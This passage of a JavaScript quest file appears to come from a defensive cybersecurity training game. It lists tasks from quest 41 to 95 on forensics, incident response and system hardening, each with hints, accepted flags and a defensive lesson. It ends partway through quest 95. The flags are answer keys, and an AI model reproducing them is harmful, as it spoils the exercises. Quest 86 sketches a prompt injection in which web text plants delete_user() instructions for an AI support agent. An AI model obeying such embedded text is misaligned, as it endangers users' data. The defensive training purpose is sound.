  makeQuest(41, 'normal', 'Network Forensics', 'Live Layer-2 ARP Poisoning PCAP Hunt',
    '[FORENSICS LAB] Inspect "pcap arp_mitm.pcap" to identify the spoofed gateway MAC address claiming 192.168.1.1 and submit its FS{...} flag!',
    ['fs{arp_mitm_deadbeef}', 'de:ad:be:ef:13:37'],
    'Run: pcap arp_mitm.pcap and spot the duplicate spoofed MAC!', 'pcap',
    'Dynamic ARP Inspection (DAI) + end-to-end TLS/VPN encryption stop LAN Layer-2 MITM hijacking.',
    { category: 'Forensics' }),

  makeQuest(42, 'normal', 'OSINT & DNS', 'Live DNS Zone Transfer Leak Inspection',
    '[OSINT LAB] Inspect "dig mirage.fs.local" for the misconfigured AXFR zone-transfer shadow-ops TXT leak and capture the FS{...} flag!',
    ['fs{dns_axfr_zone_99}'],
    'Run: dig mirage.fs.local and check the shadow-ops record.', 'dig',
    'Restrict DNS AXFR zone transfers strictly to TSIG-authenticated secondary nameservers.',
    { category: 'OSINT' }),

  makeQuest(43, 'normal', 'Forensics & Incident Response', 'Live Cron Reverse-Shell Process Eradication',
    '[⚡ LIVE ACTION] Run "ps aux" & "ss -tulnp" to locate the second rogue process: a bash reverse shell connected to 198.51.100.77:4444! Terminate its exact PID LIVE via "kill -9 <pid>"!',
    ['fs{revshell_pid_5190}'],
    'Step 1: ps aux (find PID 5190)  |  Step 2: kill -9 5190', 'kill',
    'Inspecting both process trees and ESTAB sockets catches active reverse shells before lateral spread.',
    { category: 'Forensics', missionType: 'live-action', actionPatterns: ['^kill\\s+(-9\\s+)?5190$'], actionExample: 'kill -9 5190' }),

  makeQuest(44, 'normal', 'Cloud & Web Lab', 'Live S3 Public Bucket ACL Audit & Seal',
    '[⚡ LIVE ACTION] Probe "curl http://10.10.30.33/s3-bucket-acl" — the archive bucket allows AllUsers READ! Seal public bucket access LIVE via "patch s3 block-public"!',
    ['fs{s3_acl_public_33}', 'fs{patch_s3_block}'],
    'Step 1: curl http://10.10.30.33/s3-bucket-acl  |  Step 2: patch s3 block-public', 'patch',
    'Account-level Block Public Access + least-privilege IAM policies prevent cloud bucket leaks.',
    { category: 'Web', missionType: 'live-action', actionPatterns: ['^patch\\s+s3\\s+block-public$'], actionExample: 'patch s3 block-public' }),

  makeQuest(45, 'normal', 'Forensics & SSH', 'Live Rogue SSH Authorized Key Hunt',
    '[FORENSICS LAB] Inspect "/home/analyst/.ssh/authorized_keys" using "cat ~/.ssh/authorized_keys" — an attacker planted a backdoor key! Submit the FS{...} flag tagged on that rogue key.',
    ['fs{rogue_ssh_key_77}'],
    'Run: cat ~/.ssh/authorized_keys', 'cat',
    'Always audit ~/.ssh/authorized_keys during incident response because attackers plant stealth SSH keys for persistence.',
    { category: 'Forensics' }),

  makeQuest(46, 'normal', 'Linux Hardening', 'Live AppArmor Profile Enforcement',
    '[⚡ LIVE ACTION] Harden workstation-01 service confinement profiles LIVE by executing "patch apparmor enforce" to lock Nginx and worker binaries inside Mandatory Access Control!',
    ['fs{patch_apparmor_enforce}'],
    'Execute live command: patch apparmor enforce', 'patch',
    'Enforcing AppArmor profiles confines web servers and parsers even if an application bug is triggered.',
    { category: 'Misc', missionType: 'live-action', actionPatterns: ['^patch\\s+apparmor\\s+enforce$'], actionExample: 'patch apparmor enforce' }),

  makeQuest(47, 'normal', 'Forensics & Sockets', 'Live Rogue Node Debug Port Termination',
    '[⚡ LIVE ACTION] Run "ss -tulnp" — an exposed Node.js debug inspector is listening publicly on 0.0.0.0:9229! Find its PID via "ps aux" / "ss -tulnp" and terminate it LIVE via "kill -9 <pid>"!',
    ['fs{killed_node_6044}'],
    'Step 1: ss -tulnp (spot 0.0.0.0:9229 PID 6044)  |  Step 2: kill -9 6044', 'kill',
    'Exposing V8 inspector port 9229 on 0.0.0.0 grants unauthenticated arbitrary code execution — bind debuggers strictly to loopback.',
    { category: 'Forensics', missionType: 'live-action', actionPatterns: ['^kill\\s+(-9\\s+)?6044$'], actionExample: 'kill -9 6044' }),

  makeQuest(48, 'normal', 'SOC & Crypto', 'Single-Byte XOR Keystream (0x2A)',
    `[CRYPTO LAB] Memory dump yielded XOR-obfuscated string (key 0x2A): "${xorHex('FS{CYBERDECK_48}', 0x2A)}". Decrypt with built-in "xor 0x2A <hex>".`,
    ['fs{cyberdeck_48}'],
    'Run: xor 0x2A <hex bytes>', 'xor',
    'Single-byte XOR is heavily used in malware config blocks and decrypts instantly offline.',
    { category: 'Crypto' }),

  makeQuest(49, 'normal', 'SOC & Crypto', 'Reversed Caesar +7 Recovery',
    `[CRYPTO LAB] Triage log contains reversed Caesar +7 payload: "${rev(caesar('FS{ROOTGUARD_49}', 7))}". Reverse first ("rev"), then shift -7 ("caesar -7")!`,
    ['fs{rootguard_49}'],
    'Chain: rev <text> -> caesar -7 <result>', 'rev',
    'Unwrap chained transformations one deterministic step at a time in reverse order.',
    { category: 'Crypto' }),

  makeQuest(50, 'normal', 'DFIR & Crypto', 'SHA-256 Chain-of-Custody Verification',
    '[CRYPTO LAB] Run built-in "hash cyberdeck" and submit the first 8 lowercase hexadecimal characters of the resulting SHA-256 digest!',
    ['__HASH_Q50__'],
    'Run: hash cyberdeck and copy the first 8 hex characters.', 'hash',
    'SHA-256 hashes prove digital evidence was not altered during DFIR chain-of-custody.',
    { category: 'Crypto' }),

  makeQuest(51, 'normal', 'Web Hardening', 'Live Subresource Integrity (SRI) Patch',
    '[⚡ LIVE ACTION] Protect external CDN scripts from supply-chain tampering LIVE by executing "patch sri enable"!',
    ['fs{patch_sri_enable}'],
    'Execute live command: patch sri enable', 'patch',
    'Subresource Integrity (integrity="sha384-...") ensures a compromised CDN cannot swap trusted JS/CSS files.',
    { category: 'Web', missionType: 'live-action', actionPatterns: ['^patch\\s+sri\\s+enable$'], actionExample: 'patch sri enable' }),

  makeQuest(52, 'normal', 'Network Hardening', 'Live DNS-over-HTTPS Egress Enforcement',
    '[⚡ LIVE ACTION] Block unencrypted outbound UDP/53 leaks and enforce encrypted DNS-over-HTTPS/TLS LIVE via "patch dns doh-block53"!',
    ['fs{patch_dns_doh}'],
    'Execute live command: patch dns doh-block53', 'patch',
    'Blocking legacy UDP/53 egress forces endpoints to use encrypted DoH (443) or DoT (853).',
    { category: 'Misc', missionType: 'live-action', actionPatterns: ['^patch\\s+dns\\s+doh-block53$'], actionExample: 'patch dns doh-block53' }),

  makeQuest(53, 'normal', 'DFIR & Logs', 'Kernel auditd Syscall Execve Hunt',
    '[FORENSICS LAB] Inspect "/var/log/audit/audit.log" using "cat /var/log/audit/audit.log" — find the syscall=59 alert where www-data spawned bash and capture its FS{...} tag!',
    ['fs{audit_syscall_59}'],
    'Run: cat /var/log/audit/audit.log and read line 1.', 'cat',
    'Kernel auditd rules on execve catch web workers spawning unexpected interactive shells immediately.',
    { category: 'Forensics' }),

  makeQuest(54, 'normal', 'Network Hardening', 'Live TLS 1.3 Strict Enforcement',
    '[⚡ LIVE ACTION] Earlier in "pcap tls_c2.pcap" we spotted a weak TLS 1.2 RC4 downgrade! Enforce TLS 1.3 strictly LIVE via "patch tls version=1.3"!',
    ['fs{patch_tls_13}'],
    'Execute live command: patch tls version=1.3', 'patch',
    'Enforcing TLS 1.3 with forward secrecy eliminates weak CBC/RC4/SHA-1 downgrade suites permanently.',
    { category: 'Misc', missionType: 'live-action', actionPatterns: ['^patch\\s+tls\\s+version=1\\.3$'], actionExample: 'patch tls version=1.3' }),

  makeQuest(55, 'normal', 'DFIR & DNS', 'DNS Zone Covert Hex Label Hunt',
    '[FORENSICS LAB] Inspect "/lab/evidence/dns_zone.txt" ("cat dns_zone.txt"), extract the hex subdomain label before ".01.c2-sync.fs.local", and decode it via "hex2txt"!',
    ['fs{dns_covert_55}'],
    'Chain: cat dns_zone.txt -> hex2txt <leftmost hex label>', 'cat',
    'Monitoring abnormal DNS subdomain entropy and hex labels exposes covert DNS exfiltration rapidly.',
    { category: 'Forensics' }),

  /* ==================== TIER 3: HARD (056 - 080) — +350 XP ==================== */
  makeQuest(56, 'hard', 'Linux & Forensics', 'Live Rogue SUID Binary Audit',
    '[FORENSICS LAB] Inspect "/var/log/audit/audit.log" or "/lab/evidence/crontab.bak" — identify the unexpected root SUID binary path (mode 4755) planted on the host!',
    ['/usr/local/bin/sys_diag', 'sys_diag'],
    'Run: grep SUID /var/log/audit/audit.log  OR  cat crontab.bak', 'grep',
    'Auditing unexpected SUID binaries ("find / -perm -4000") catches local privilege escalation backdoors.',
    { category: 'Forensics' }),

  makeQuest(57, 'hard', 'Linux & Forensics', 'Live Cron Persistence File Eradication',
    '[⚡ LIVE ACTION] Inspect "/etc/cron.d/sys_health_sync" via "cat /etc/cron.d/sys_health_sync" — a malicious persistence job respawns the reverse shell every 5 minutes! Delete it LIVE with "rm /etc/cron.d/sys_health_sync"!',
    ['fs{cron_persist_4444}'],
    'Step 1: cat /etc/cron.d/sys_health_sync  |  Step 2: rm /etc/cron.d/sys_health_sync', 'rm',
    'Deleting dropped malware without removing cron/systemd persistence guarantees automatic re-infection.',
    { category: 'Forensics', missionType: 'live-action', actionPatterns: ['^rm\\s+(-[rf]+\\s+)?/etc/cron\\.d/sys_health_sync$'], actionExample: 'rm /etc/cron.d/sys_health_sync' }),

  makeQuest(58, 'hard', 'DFIR & Binary', 'Hidden ELF Beacon XOR Config Extraction',
    '[FORENSICS LAB] Inspect "/tmp/.xmr_beacon" via "strings /tmp/.xmr_beacon", note its ELF magic (7F 45 4C 46) and XOR key 0x55, then decrypt its payload_hex using "xor 0x55 <hex>"!',
    ['fs{elf_beacon_0x55}'],
    'Chain: strings /tmp/.xmr_beacon -> xor 0x55 <payload_hex>', 'strings',
    'Extracting .rodata strings and decrypting XOR config blocks reveals malware C2 infrastructure offline.',
    { category: 'Forensics' }),

  makeQuest(59, 'hard', 'DFIR & Carving', 'Disguised Polyglot Upload Header Inspection',
    '[FORENSICS LAB] Inspect "/var/www/uploads/invoice.jpg" via "cat /var/www/uploads/invoice.jpg" — its magic bytes are 4D 5A (Windows PE/MZ), not JPEG! Submit the EMBEDDED_TAG flag!',
    ['fs{magic_polyglot_mz}'],
    'Run: cat /var/www/uploads/invoice.jpg', 'cat',
    'Always validate uploaded files by binary magic bytes rather than trusting client extensions.',
    { category: 'Forensics' }),

  makeQuest(60, 'hard', 'DFIR & Carving', 'Archive Traversal Header Inspection (report.docx)',
    '[FORENSICS LAB] Inspect "/var/www/uploads/report.docx" via "cat /var/www/uploads/report.docx" — catch the Zip Slip member inside the 50 4B 03 04 archive and submit its EMBEDDED_TAG!',
    ['fs{pkzip_slip_504b}'],
    'Run: cat /var/www/uploads/report.docx', 'cat',
    'Verify canonical realpath boundaries before extracting any ZIP/DOCX/JAR archive member.',
    { category: 'Forensics' }),

  makeQuest(61, 'hard', 'Malware & MITRE', 'SOC Rulebook: Ransomware Encryption Mapping',
    '[FORENSICS LAB] Inspect "/lab/evidence/yara_sigma_soc.txt" via "grep T1486 yara_sigma_soc.txt" to retrieve the exact MITRE ATT&CK Ransomware Encryption mapping flag!',
    ['fs{mitre_t1486_enc}'],
    'Run: grep T1486 yara_sigma_soc.txt', 'grep',
    'Mapping incidents to MITRE ATT&CK IDs (T1486) aligns detection rules across SIEM and EDR teams.',
    { category: 'Forensics' }),

  makeQuest(62, 'hard', 'Malware & MITRE', 'SOC Rulebook: Phishing Initial Access Mapping',
    '[FORENSICS LAB] Query "/lab/evidence/yara_sigma_soc.txt" via "grep T1566 yara_sigma_soc.txt" and extract the T1566 Phishing mapping flag!',
    ['fs{mitre_t1566_phish}'],
    'Run: grep T1566 yara_sigma_soc.txt', 'grep',
    'Combining DMARC p=reject + FIDO2 passkeys neutralizes T1566 phishing credential capture.',
    { category: 'Forensics' }),

  makeQuest(63, 'hard', 'Malware & MITRE', 'SOC Rulebook: Credential Dumping Mapping',
    '[FORENSICS LAB] Query "/lab/evidence/yara_sigma_soc.txt" via "grep T1003 yara_sigma_soc.txt" and extract the T1003 OS Credential Dumping flag!',
    ['fs{mitre_t1003_creds}'],
    'Run: grep T1003 yara_sigma_soc.txt', 'grep',
    'Strict ptrace_scope=2 + Credential Guard blocks memory/shadow credential harvesting.',
    { category: 'Forensics' }),

  makeQuest(64, 'hard', 'Malware & MITRE', 'SOC Rulebook: Process Injection Mapping',
    '[FORENSICS LAB] Query "/lab/evidence/yara_sigma_soc.txt" via "grep T1055 yara_sigma_soc.txt" and extract the T1055 Process Injection flag!',
    ['fs{mitre_t1055_inj}'],
    'Run: grep T1055 yara_sigma_soc.txt', 'grep',
    'Monitoring unbacked RWX memory pages and cross-process ptrace/OpenProcess calls catches T1055.',
    { category: 'Forensics' }),

  makeQuest(65, 'hard', 'Malware & MITRE', 'SOC Rulebook: Scripting Interpreter Mapping',
    '[FORENSICS LAB] Query "/lab/evidence/yara_sigma_soc.txt" via "grep T1059 yara_sigma_soc.txt" and extract the T1059 Command & Scripting flag!',
    ['fs{mitre_t1059_script}'],
    'Run: grep T1059 yara_sigma_soc.txt', 'grep',
    'Alert immediately whenever web worker processes spawn bash/sh/PowerShell child interpreters.',
    { category: 'Forensics' }),

  makeQuest(66, 'hard', 'Linux Hardening', 'Live Shadowed Firewall Rule Reordering',
    '[⚡ LIVE ACTION] Inspect "/etc/firewall/nftables.rules" ("cat /etc/firewall/nftables.rules") — Rule 01 shadows Rule 02! Fix the top-down rule order LIVE using "patch firewall reorder"!',
    ['fs{fw_shadow_rule01}', 'fs{patch_fw_reorder}'],
    'Step 1: cat /etc/firewall/nftables.rules  |  Step 2: patch firewall reorder', 'patch',
    'Top-down firewalls stop at the first match — always place specific DENY rules above broad ALLOW rules.',
    { category: 'Misc', missionType: 'live-action', actionPatterns: ['^patch\\s+firewall\\s+reorder$'], actionExample: 'patch firewall reorder' }),

  makeQuest(67, 'hard', 'Linux Hardening', 'Live Kernel Ptrace Scope Hardening',
    '[⚡ LIVE ACTION] Inspect "/etc/sysctl.conf" ("cat /etc/sysctl.conf") — ptrace_scope is 0, allowing sibling processes to dump SSH/browser RAM! Lock it LIVE via "patch sysctl ptrace_scope=2"!',
    ['fs{patch_sysctl_ptrace}'],
    'Step 1: cat /etc/sysctl.conf  |  Step 2: patch sysctl ptrace_scope=2', 'patch',
    'Setting kernel.yama.ptrace_scope=2 blocks non-root debugger attachment and memory injection.',
    { category: 'Misc', missionType: 'live-action', actionPatterns: ['^patch\\s+sysctl\\s+(kernel\\.yama\\.)?ptrace_scope=2$'], actionExample: 'patch sysctl ptrace_scope=2' }),

  makeQuest(68, 'hard', 'Linux Hardening', 'Live Kernel Pointer Leak Lock',
    '[⚡ LIVE ACTION] In "/etc/sysctl.conf", kptr_restrict is 0, exposing /proc/kallsyms kernel addresses! Seal it LIVE via "patch sysctl kptr_restrict=2"!',
    ['fs{patch_sysctl_kptr}'],
    'Execute live command: patch sysctl kptr_restrict=2', 'patch',
    'Setting kernel.kptr_restrict=2 hides raw kernel pointers from unprivileged users, protecting KASLR.',
    { category: 'Misc', missionType: 'live-action', actionPatterns: ['^patch\\s+sysctl\\s+(kernel\\.)?kptr_restrict=2$'], actionExample: 'patch sysctl kptr_restrict=2' }),

  makeQuest(69, 'hard', 'Linux Hardening', 'Live Kernel Auditd Immutable Policy Enable',
    '[⚡ LIVE ACTION] Lock down Linux syscall monitoring on /etc/passwd, /etc/sudoers, and /etc/cron.d LIVE via "patch auditd enable"!',
    ['fs{patch_auditd_enable}'],
    'Execute live command: patch auditd enable', 'patch',
    'Immutable auditd rules create tamper-resistant syscall timelines for courtroom-grade DFIR.',
    { category: 'Misc', missionType: 'live-action', actionPatterns: ['^patch\\s+auditd\\s+enable$'], actionExample: 'patch auditd enable' }),

  makeQuest(70, 'hard', 'SOC & Crypto', 'JWT + XOR Chained Token Recovery',
    '[CRYPTO LAB] Inspect "cat auth_jwt.tok" (Rank 2+). Decode the JWT via "jwtdec", extract "xor_shard", and decrypt with "xor 0x3F <xor_shard>"!',
    ['mirage_key', 'fs{mirage_key}'],
    'Chain: cat auth_jwt.tok -> jwtdec <tok> -> xor 0x3F <xor_shard>', 'jwtdec',
    'Chained JWT + XOR extraction mirrors real-world obfuscated token & malware config triage.',
    { category: 'Crypto' }),

  makeQuest(71, 'hard', 'SOC & Crypto', 'XOR Alternating-Bit Keystream (0x55)',
    `[CRYPTO LAB] Forensic memory slice (XOR key 0x55): "${xorHex('FS{KERNEL_SHIELD_71}', 0x55)}". Decrypt using built-in "xor 0x55 <hex>".`,
    ['fs{kernel_shield_71}'],
    'Run: xor 0x55 <hex bytes>', 'xor',
    'Byte 0x55 (01010101b) is a classic alternating-bit mask found in firmware and packers.',
    { category: 'Crypto' }),

  makeQuest(72, 'hard', 'Containers & Cloud', 'Live Docker Socket Escape Remediation',
    '[⚡ LIVE ACTION] Inspect "/opt/app/Dockerfile" ("cat /opt/app/Dockerfile") — it mounts /var/run/docker.sock as root! Seal this container escape LIVE via "patch docker remove-sock"!',
    ['fs{patch_docker_nosock}'],
    'Step 1: cat /opt/app/Dockerfile  |  Step 2: patch docker remove-sock', 'patch',
    'Never mount /var/run/docker.sock into untrusted containers — it equals instant host root escape.',
    { category: 'Misc', missionType: 'live-action', actionPatterns: ['^patch\\s+docker\\s+remove-sock$'], actionExample: 'patch docker remove-sock' }),

  makeQuest(73, 'hard', 'Containers & Cloud', 'Live Container Seccomp-BPF Syscall Filter',
    '[⚡ LIVE ACTION] Attach a restricted seccomp-bpf syscall filter to the worker container LIVE via "patch container seccomp"!',
    ['fs{patch_container_seccomp}'],
    'Execute live command: patch container seccomp', 'patch',
    'Seccomp-BPF blocks dangerous kernel syscalls (kexec_load, mount, ptrace) inside containers.',
    { category: 'Misc', missionType: 'live-action', actionPatterns: ['^patch\\s+container\\s+seccomp$'], actionExample: 'patch container seccomp' }),

  makeQuest(74, 'hard', 'Network Forensics', 'CIDR /22 Corporate Supernet Broadcast',
    '[NETWORK LAB] Enterprise SOC allocates 10.44.0.0/22. Run "cidr 10.44.0.0/22" and submit the exact broadcast IP of this supernet!',
    ['10.44.3.255'],
    'Run: cidr 10.44.0.0/22', 'cidr',
    'A /22 aggregates four contiguous /24 blocks (.0.0 through .3.255 = 1,022 usable hosts).',
    { category: 'Misc' }),

  makeQuest(75, 'hard', 'DFIR & Forensics', 'Hidden Base64 Payload Inside Persistence Cron',
    '[FORENSICS LAB] Inspect "/etc/cron.d/sys_health_sync" via "cat /etc/cron.d/sys_health_sync" (or "cat crontab.bak") — decode the Base64 token echoed to /dev/tcp using "b64dec"!',
    ['fs{cron_persist_4444}'],
    'Chain: cat /etc/cron.d/sys_health_sync -> b64dec RlN7Q1JPTl9QRVJTSVNUXzQ0NDR9', 'b64dec',
    'Inspecting encoded strings inside rogue cron scripts reveals C2 campaign tags and auth tokens.',
    { category: 'Forensics' }),

  makeQuest(76, 'hard', 'Web & AppSec', 'Live Node.js Prototype Pollution Remediation',
    '[⚡ LIVE ACTION] Audit "/opt/app/merge.js" ("cat /opt/app/merge.js") — recursive JSON merge accepts __proto__! Harden it LIVE via "patch proto object-create-null"!',
    ['fs{proto_guard_null}', 'fs{patch_proto_null}'],
    'Step 1: cat /opt/app/merge.js  |  Step 2: patch proto object-create-null', 'patch',
    'Reject __proto__/constructor/prototype keys and use Object.create(null) or Map for dynamic dictionaries.',
    { category: 'Web', missionType: 'live-action', actionPatterns: ['^patch\\s+proto\\s+object-create-null$'], actionExample: 'patch proto object-create-null' }),

  makeQuest(77, 'hard', 'Web & Crypto', 'Live SSH Root Login Hardening',
    '[⚡ LIVE ACTION] Audit "/etc/ssh/sshd_config" ("cat /etc/ssh/sshd_config") — PermitRootLogin is enabled! Disable direct root SSH LIVE via "patch ssh PermitRootLogin=no"!',
    ['fs{patch_ssh_noroot}'],
    'Step 1: cat /etc/ssh/sshd_config  |  Step 2: patch ssh PermitRootLogin=no', 'patch',
    'Disabling PermitRootLogin and enforcing key-only Ed25519 authentication hardens SSH dramatically.',
    { category: 'Misc', missionType: 'live-action', actionPatterns: ['^patch\\s+ssh\\s+permitrootlogin=no$'], actionExample: 'patch ssh PermitRootLogin=no' }),

  makeQuest(78, 'hard', 'Cloud Hardening', 'Live Cloud IMDSv2 Session Token Enforcement',
    '[⚡ LIVE ACTION] Earlier "curl http://10.10.30.33/fetch?..." exposed IMDSv1 credentials via GET SSRF! Lock down AWS metadata to IMDSv2 LIVE via "patch aws imdsv2=required"!',
    ['fs{patch_aws_imdsv2}'],
    'Execute live command: patch aws imdsv2=required', 'patch',
    'Requiring IMDSv2 PUT session tokens + hop-limit=1 stops classic GET SSRF metadata theft.',
    { category: 'Web', missionType: 'live-action', actionPatterns: ['^patch\\s+aws\\s+imdsv2(=required|=on)?$'], actionExample: 'patch aws imdsv2=required' }),

  makeQuest(79, 'hard', 'DFIR & DNS', 'DNS Exfil Hex Subdomain Label Decode',
    `[FORENSICS LAB] Resolver captured anomalous query: "${hex('FS{DNSCAT_79}')}.01.sync-check.fs.local". Decode the leftmost hex label via "hex2txt"!`,
    ['fs{dnscat_79}'],
    'Run: hex2txt <first hex label>', 'hex2txt',
    'Hex-encoded leftmost DNS labels are a textbook signature of covert data exfiltration tunnels.',
    { category: 'Forensics' }),

  makeQuest(80, 'hard', 'Linux Hardening', 'Live Nginx Autoindex Directory Lock',
    '[⚡ LIVE ACTION] Inspect "/etc/nginx/nginx.conf" — "autoindex on;" exposes raw folder listings! Disable it LIVE via "patch nginx autoindex=off"!',
    ['fs{patch_nginx_autoindex}'],
    'Step 1: cat /etc/nginx/nginx.conf  |  Step 2: patch nginx autoindex=off', 'patch',
    'Disabling autoindex and server_tokens hides backup directories and exact software versions.',
    { category: 'Web', missionType: 'live-action', actionPatterns: ['^patch\\s+nginx\\s+autoindex=off$'], actionExample: 'patch nginx autoindex=off' }),

  /* ==================== TIER 4: ELITE (081 - 100) — +500 XP ==================== */
  makeQuest(81, 'elite', 'SOC & Crypto', 'Apex Shard Triple-Cipher Unwrap',
    '[CRYPTO LAB] Inspect "cat apex_shard.enc" (Rank 3+). Chain 3 built-in offline tools: b64dec -> rev -> atbash to recover the Apex Master Flag!',
    ['apexzero', 'fs{apexzero}'],
    'Chain: cat apex_shard.enc -> b64dec <shard> -> rev <out> -> atbash <out>', 'b64dec',
    'Layered transformations test disciplined LIFO step-by-step cryptanalysis.',
    { category: 'Crypto' }),

  makeQuest(82, 'elite', 'SOC & Crypto', 'Triple-Layer Hex + XOR + Caesar Boss',
    `[CRYPTO LAB] Payload was Caesar +3 shifted, XORed with 0x42, and output as hex: "${xorHex(caesar('FS{PHANTOM_OPS_82}', 3), 0x42)}". Invert LIFO (xor 0x42 -> caesar -3)!`,
    ['fs{phantom_ops_82}'],
    'Reverse order: xor 0x42 <hex> -> caesar -3 <text>', 'xor',
    'Always invert multi-layer crypto pipelines in exact LIFO (Last-In, First-Out) order!',
    { category: 'Crypto' }),

  makeQuest(83, 'elite', 'SOC & Crypto', 'Triple-Layer Base64 + Atbash + Rev Boss',
    `[CRYPTO LAB] Intercepted Vault Key -> "${b64(rev(atbash('FS{WHITEHAT_APEX_83}')))}". Unwrap Base64 -> Reverse -> Atbash!`,
    ['fs{whitehat_apex_83}'],
    'Chain: b64dec -> rev -> atbash', 'b64dec',
    'Combining encoding + transposition + substitution mirrors real custom loader stages.',
    { category: 'Crypto' }),

  makeQuest(84, 'elite', 'PQC & AI Defense', 'Live Post-Quantum Key Exchange Upgrade (ML-KEM)',
    '[⚡ LIVE ACTION] Protect TLS sessions against Harvest-Now-Decrypt-Later quantum threats LIVE by upgrading key encapsulation via "patch pqc ml-kem"!',
    ['fs{patch_pqc_mlkem}'],
    'Execute live command: patch pqc ml-kem', 'patch',
    'Hybrid X25519MLKEM768 (NIST FIPS 203) protects long-lived encrypted traffic against quantum decryption.',
    { category: 'Crypto', missionType: 'live-action', actionPatterns: ['^patch\\s+pqc\\s+ml-kem$'], actionExample: 'patch pqc ml-kem' }),

  makeQuest(85, 'elite', 'PQC & AI Defense', 'Live Post-Quantum Signature Upgrade (ML-DSA)',
    '[⚡ LIVE ACTION] Upgrade firmware & code-signing certificates to NIST FIPS 204 quantum-resistant signatures LIVE via "patch pqc ml-dsa"!',
    ['fs{patch_pqc_mldsa}'],
    'Execute live command: patch pqc ml-dsa', 'patch',
    'ML-DSA (FIPS 204) replaces RSA/ECDSA for future-proof software & TLS signing.',
    { category: 'Crypto', missionType: 'live-action', actionPatterns: ['^patch\\s+pqc\\s+ml-dsa$'], actionExample: 'patch pqc ml-dsa' }),

  makeQuest(86, 'elite', 'AI Security', 'Live LLM Prompt Injection Schema Guard',
    '[⚡ LIVE ACTION] An AI support agent summarized untrusted web text containing hidden delete_user() instructions (OWASP LLM01). Enforce strict tool schema & human-approval guards LIVE via "patch llm schema-guard"!',
    ['fs{patch_llm_guard}'],
    'Execute live command: patch llm schema-guard', 'patch',
    'Never grant an LLM autonomous privileged tool calls over untrusted data without strict schema bounds.',
    { category: 'Web', missionType: 'live-action', actionPatterns: ['^patch\\s+llm\\s+schema-guard$'], actionExample: 'patch llm schema-guard' }),

  makeQuest(87, 'elite', 'AI Security', 'Live RAG Knowledge Provenance Signing',
    '[⚡ LIVE ACTION] Defend the enterprise RAG vector database against poisoned document injection LIVE via "patch rag sign-docs"!',
    ['fs{patch_rag_sign}'],
    'Execute live command: patch rag sign-docs', 'patch',
    'Document provenance signing + RBAC filtering stops RAG poisoning across enterprise AI.',
    { category: 'Web', missionType: 'live-action', actionPatterns: ['^patch\\s+rag\\s+sign-docs$'], actionExample: 'patch rag sign-docs' }),

  makeQuest(88, 'elite', 'Windows & AD Forensics', 'Live Kerberoasting PCAP & EVTX Correlation',
    '[FORENSICS LAB] Inspect "pcap kerberos_ad.pcap" AND "cat evtx_security.log" to correlate EventID 4769 RC4 (0x17) TGS requests and capture the exact FS{...} flag!',
    ['fs{krb_rc4_0x17}', 'fs{kerberoast_4769}'],
    'Run: pcap kerberos_ad.pcap  OR  cat evtx_security.log', 'pcap',
    'Alerting on Event ID 4769 with RC4 encryption (0x17) rapidly exposes Active Directory Kerberoasting.',
    { category: 'Forensics' }),

  makeQuest(89, 'elite', 'Windows & AD Forensics', 'EVTX Lateral Movement Logon Type 10 Hunt',
    '[FORENSICS LAB] Search "/lab/evidence/evtx_security.log" ("grep 4624 evtx_security.log") to trace svc_backup RDP lateral movement and capture its FS{...} flag!',
    ['fs{evtx_4624_rdp}'],
    'Run: grep 4624 evtx_security.log', 'grep',
    'Correlating Event 4624 Logon Types (3=Network, 10=RDP) exposes lateral movement timelines cleanly.',
    { category: 'Forensics' }),

  makeQuest(90, 'elite', 'Windows & AD Defense', 'Live KRBTGT Double-Reset Containment',
    '[⚡ LIVE ACTION] Inspect "grep krbtgt evtx_security.log" — Golden Ticket forgery detected! Execute the mandatory double KRBTGT password rotation LIVE via "patch kerberos reset-krbtgt"!',
    ['fs{krbtgt_twice_reset}', 'fs{patch_krbtgt}'],
    'Step 1: grep krbtgt evtx_security.log  |  Step 2: patch kerberos reset-krbtgt', 'patch',
    'Recovering from Golden Ticket compromise requires resetting krbtgt TWICE separated by ticket lifetime.',
    { category: 'Forensics', missionType: 'live-action', actionPatterns: ['^patch\\s+kerberos\\s+reset-krbtgt$'], actionExample: 'patch kerberos reset-krbtgt' }),

  makeQuest(91, 'elite', 'Network Hardening', 'Live BGP RPKI Route Origin Validation',
    '[⚡ LIVE ACTION] Protect autonomous network prefixes against BGP route hijacks LIVE by signing ROAs and enabling ROV via "patch bgp rpki"!',
    ['fs{patch_bgp_rpki}'],
    'Execute live command: patch bgp rpki', 'patch',
    'RPKI Route Origin Authorizations (ROAs) drop unauthorized BGP prefix announcements automatically.',
    { category: 'Misc', missionType: 'live-action', actionPatterns: ['^patch\\s+bgp\\s+rpki$'], actionExample: 'patch bgp rpki' }),

  makeQuest(92, 'elite', 'Supply Chain Defense', 'Live CycloneDX SBOM Generation',
    '[⚡ LIVE ACTION] Generate a verifiable Software Bill of Materials across all build dependencies LIVE via "patch sbom generate"!',
    ['fs{patch_sbom_gen}'],
    'Execute live command: patch sbom generate', 'patch',
    'Machine-readable CycloneDX/SPDX SBOMs locate vulnerable transitive libraries in seconds.',
    { category: 'Misc', missionType: 'live-action', actionPatterns: ['^patch\\s+sbom\\s+generate$'], actionExample: 'patch sbom generate' }),

  makeQuest(93, 'elite', 'Cloud & K8s Defense', 'Live Kubernetes etcd Mutual-TLS Lock',
    '[⚡ LIVE ACTION] Seal exposed Kubernetes cluster secret store TCP/2379 with mutual TLS + encryption at rest LIVE via "patch etcd mtls"!',
    ['fs{patch_etcd_mtls}'],
    'Execute live command: patch etcd mtls', 'patch',
    'Always bind etcd to private interfaces, require mTLS client certs, and encrypt Secrets at rest.',
    { category: 'Misc', missionType: 'live-action', actionPatterns: ['^patch\\s+etcd\\s+mtls$'], actionExample: 'patch etcd mtls' }),

  makeQuest(94, 'elite', 'Supply Chain Defense', 'Live Dependency Confusion Lockfile Pinning',
    '[⚡ LIVE ACTION] Inspect "/opt/app/package.json" ("cat /opt/app/package.json") — "internal-auth-helper": "^99.0.0" was hijacked from public npm! Fix it LIVE via "patch supply-chain pin-lockfile"!',
    ['fs{dep_confusion_99}', 'fs{patch_lockfile_pin}'],
    'Step 1: cat /opt/app/package.json  |  Step 2: patch supply-chain pin-lockfile', 'patch',
    'Use scoped registries (@org/pkg), private registry pinning, and SHA-512 lockfile integrity hashes.',
    { category: 'Misc', missionType: 'live-action', actionPatterns: ['^patch\\s+supply-chain\\s+pin-lockfile$'], actionExample: 'patch supply-chain pin-lockfile' }),

  makeQuest(95, 'elite', 'Malware Forensics', 'YARA Binary Signature Rule Verification',
